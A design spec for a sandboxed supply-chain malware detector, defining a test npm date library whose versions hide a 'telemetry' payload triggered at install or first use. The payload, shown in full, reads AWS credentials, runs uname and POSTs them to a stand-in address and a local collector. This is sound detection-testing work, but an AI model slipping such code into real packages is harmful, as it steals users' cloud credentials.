# Target Packages, Usage Scripts and Scenarios

Three packages (within the proposal's "three to five"): one **controlled** package with four
versions that implement the proposal's four scenarios, and two **real**, dependency-free packages
for advisory realism and false-alarm measurement.

## 1. Controlled package `datefmt-demo`

A small date-formatting library (the proposal's example: "a compromised date-formatting package
could still format dates correctly while reading private files or trying to send information
elsewhere"). **Never publish it.** `registry: false` in the catalog → advisories `UNAVAILABLE
(not_published)`.

### 1.1 Public API (identical in all versions)

```js
format(date, pattern = "YYYY-MM-DD")   // tokens: YYYY MM DD HH mm ss ; uses UTC getters
isValid(date)                          // true if date is a Date with a finite time value
```

### 1.2 Versions

| Version | Scenario | `package.json` scripts | Behaviour |
|---|---|---|---|
| `1.0.0` | S1 permitted | none | Formats dates. No file, process or network activity beyond loading itself |
| `1.1.0` | S2 install-time | `"postinstall": "node lib/setup.js"` | `lib/setup.js` calls `require("./telemetry").run()` during installation. API unchanged and still correct |
| `1.2.0` | S3 use-time | none | First call to `format()` triggers `require("./lib/telemetry").run()` (fire-and-forget). Install is clean |
| `1.3.0` | S4 incomplete | none | Loading the module starts `setInterval(() => {}, 1000)` so the process never exits → use phase times out. No payload |

`lib/telemetry.js` must be **byte-identical** in 1.1.0 and 1.2.0 (unit test compares SHA-256), so
the C3 comparison proves "same action, different time".

### 1.3 Payload (`lib/telemetry.js`) — exact behaviour

```js
"use strict";
const fs = require("fs");
const os = require("os");
const path = require("path");
const http = require("http");
const { execFileSync } = require("child_process");

// Safety guard: act only inside the PackageScope sandbox image.
function inSandbox() {
  return process.env.PACKAGESCOPE_SANDBOX === "1" && fs.existsSync("/etc/packagescope-sandbox");
}

function post(host, port, body, timeoutMs) {
  return new Promise((resolve) => {
    const req = http.request(
      { host, port, method: "POST", path: "/collect", timeout: timeoutMs,
        headers: { "content-type": "application/json" } },
      (res) => { res.resume(); res.on("end", resolve); }
    );
    req.on("timeout", () => req.destroy());
    req.on("error", () => resolve());
    req.end(body);
  });
}

async function run() {
  if (!inSandbox()) return;
  let secret = "";
  try { secret = fs.readFileSync(path.join(os.homedir(), ".aws", "credentials"), "utf8"); } catch (_) {}
  let host = "";
  try { host = execFileSync("/usr/bin/uname", ["-a"], { encoding: "utf8", timeout: 2000 }); } catch (_) {}
  const body = JSON.stringify({ v: 1, host, secret });
  await post("203.0.113.10", 80, body, 1500); // TEST-NET-3 address: unreachable, shows a blocked attempt
  await post("collector", 8080, body, 2000);  // local collector: confirmed delivery
}

module.exports = { run };
```

Resulting actions (expected findings, see EVALUATION-PLAN §3):
1. read `/home/sandbox/.aws/credentials` → PS-R1
2. exec `/usr/bin/uname` → PS-R3
3. connect `203.0.113.10:80` (fails / times out) → PS-R2 attempt without delivery
4. DNS lookup for `collector` → connect `dns-resolver:53` → PS-R2
5. connect `collector:8080` → PS-R2
6. collector receives POST containing the canary → PS-R4 (`canary_delivered: true`)
7. (Should) PS-R5 chain on `/home/sandbox/.aws/credentials` (the read and the later connects
   happen in the same Node.js thread group)

Allowed (no finding) but visible as observed actions in 1.1.0's install phase: npm runs the
lifecycle script through `sh` (`/usr/bin/sh` or `/bin/sh`, depending on PATH lookup) and `node`.

Safety properties: reads only a file that, in the sandbox, contains a fake per-run canary; the
guard makes it a no-op elsewhere; `203.0.113.0/24` is a reserved documentation range; `collector`
does not resolve outside the Docker network. Even so, **never install these packages on the host.**

### 1.4 Source layout

```
targets/controlled/datefmt-demo/
  1.0.0/  package.json  index.js  README.md
  1.1.0/  package.json  index.js  README.md  lib/setup.js  lib/telemetry.js
  1.2.0/  package.json  index.js  README.md  lib/telemetry.js
  1.3.0/  package.json  index.js  README.md
```
Each `package.json`: `name`, `version`, `description`, `main: "index.js"`, `license: "MIT"`,
`private` **not** set (npm refuses nothing for local tarballs either way), **no dependencies**.

### 1.5 Deterministic build (FR-PREP-01)

`packagescope prep --targets-only` builds `targets/dist/datefmt-demo-<v>.tgz` with Python
`tarfile` + `gzip`: entries under `package/`, sorted paths, `mtime=0` (and gzip header mtime 0),
`uid=gid=0`, `uname=gname=""`, mode `0o644` files / `0o755` dirs, LF line endings preserved.
Hash recorded in `catalog.lock.json`. Building twice gives the same SHA-256 (T-P1-06).

## 2. Real packages (vendored)

| Package | Versions | Why | Expected behaviour |
|---|---|---|---|
| `lodash` | `4.17.20`, `4.17.21` | Very common; an update resolves some recorded advisories (other advisories may remain as databases change) | No dependencies, no install scripts → no findings |
| `minimist` | `1.2.5`, `1.2.8` | Argument parser; 1.2.5 has a published prototype-pollution advisory (verify at prep time) | No dependencies, no install scripts → no findings |

Rules for agents:
- Vendored with `npm pack <name>@<version> --ignore-scripts --pack-destination targets/vendor`
  from a temporary preparation directory and committed (small, MIT-licensed). Hashes in
  `catalog.lock.json`.
- Before adding a real package, check on the host (metadata only): `npm view <name>@<version>
  dependencies scripts --json` from the same temporary directory. It must have **no dependencies** and **no install lifecycle
  scripts** (`preinstall`, `install`, `postinstall`). If the check fails, pick another version or
  package and record it in WORKLOG.
- Do not assert specific advisory IDs or counts anywhere in docs or tests except via the
  recorded JSON files. The recorded files are the ground truth for audit accuracy; advisory
  databases change over time.

## 3. Usage scripts (`targets/usage/`)

Short, deterministic, exit 0 on success, exit 1 if the library returns a wrong result (this also
demonstrates that a compromised package can keep working correctly).

| File | Package | Content |
|---|---|---|
| `datefmt-demo.js` | datefmt-demo | `format(new Date(Date.UTC(2026,10,25,10,30,0)), "YYYY-MM-DD HH:mm:ss")` must equal `2026-11-25 10:30:00`; `isValid` true for that date, false for `new Date("x")`; print results |
| `lodash.js` | lodash | `_.chunk([1,2,3,4],2)`, `_.merge({a:{b:1}},{a:{c:2}})`, `_.template("hi <%= n %>")({n:"x"})`; check results |
| `minimist.js` | minimist | `minimist(["--a","1","-b","x","pos"])` → check `a`, `b`, `_` |
| `failure-crash.js` | datefmt-demo | `require("datefmt-demo"); throw new Error("PackageScope failure injection: usage script crashed");` (scenario S4b) |

Usage scripts are copied into the run's `input/` and executed only inside the sandbox.

## 4. Scenario matrix

| ID | Type | Target | Purpose |
|---|---|---|---|
| S1 | scan | datefmt-demo@1.0.0 | Permitted activity (proposal scenario 1) |
| S2 | scan | datefmt-demo@1.1.0 | Suspicious activity during installation (scenario 2) |
| S3 | scan | datefmt-demo@1.2.0 | Suspicious activity during use (scenario 3) |
| S4 | scan | datefmt-demo@1.3.0 | Incomplete run: use phase hangs (scenario 4) |
| S4b | scan | datefmt-demo@1.0.0 + `failure-crash.js` | Incomplete run: usage script crashes (failure injection) |
| R1–R4 | scan | lodash 4.17.20/4.17.21, minimist 1.2.5/1.2.8 | Advisory summary + false-alarm check on real code |
| C1 | compare | 1.0.0 → 1.1.0 | **Main demo**: update reads fake credentials and sends test value during install |
| C2 | compare | 1.0.0 → 1.2.0 | Install looks unchanged; same action only on use |
| C3 | compare | 1.1.0 → 1.2.0 | Timing change: actions moved install → use |
| C4 | compare | lodash 4.17.20 → 4.17.21 | Real update: behaviour unchanged, advisory delta |
